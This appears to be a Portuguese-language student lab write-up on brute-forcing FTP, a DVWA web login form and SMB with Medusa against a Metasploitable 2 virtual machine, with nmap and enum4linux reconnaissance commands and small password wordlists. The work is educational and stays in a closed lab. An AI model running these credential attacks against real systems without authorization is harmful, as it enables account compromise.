# Simulando um Ataque de Força Bruta com Medusa e Kali Linux

## O projeto tem como objetivo simular ataques de força bruta usando o Medusa no Kali Linux, 

## 🧪 Ambiente de Laboratório

- **Atacante:** Kali Linux — IP `192.168.56.102`
- **Alvo:** Metasploitable 2 / DVWA — IP `192.168.56.101`
- **Rede:** VirtualBox, modo *host-only*
- Ferramentas: Nmap, Medusa

> De inicio tive um pequeno com o ip, pois o kali linux estava em modo bridge, e não estava conectando com o MS. O problema foi solucionado apos eu mudar a rede para host-only.

## 🔍 Reconhecimento (Nmap)

Comando usado para identificar serviços abertos no alvo:

```bash
nmap -sV -O 192.168.56.101
```

## 📋 Criação das Wordlists

As wordlists foram criadas baseando-se em possiveis usuarios e senhas comuns.

```bash
# exemplo
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt 

echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
``` 

## 💥 Cenário 1 — Força Bruta em FTP

Comando:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```
### Esse comando faz um brute force no ftp, que foi a porta que encontramos aberta.

````bash
ftp 192.168.56.101
````

### Apos a descoberta do usuario + senha, fazemos o login via ftp.



## 💥 Cenário 2 — Formulário Web (DVWA)

Comando:

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M http -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

### Esse codigo basicamente faz um brute force em formularios.



## 💥 Cenário 3 — Password Spraying em SMB

Comando de enumeração de usuários + spraying:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```
### Esse comando serve para listar os usuarios do ip e depois da varredura ele manda o resultado em formato txt.

```bash
less enum4_output.txt
```
### Esse comando serve para visualizarmos o arquivo txt



```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```
```bash
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```
### Esse comando cria um arquivo txt com os usuarios que conseguimso e logo apos criamos um arquivo com as senhas comuns


```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
### Brute force no serviço smbnt


```bash
smbclient -L //192.168.56.101 -U msfadmin
```
### Fazendo login no usuario que conseguimos acesso


## 📚 Conclusão

Reflexão pessoal: Aprendi bastante nesse curso. Um coisa que aprendi foi a importancia de criar senhas fortes, afinal, voce pode ter varios anti-virus, seguranças etc, se tiver uma senha fraca, pode comprometer tudo.
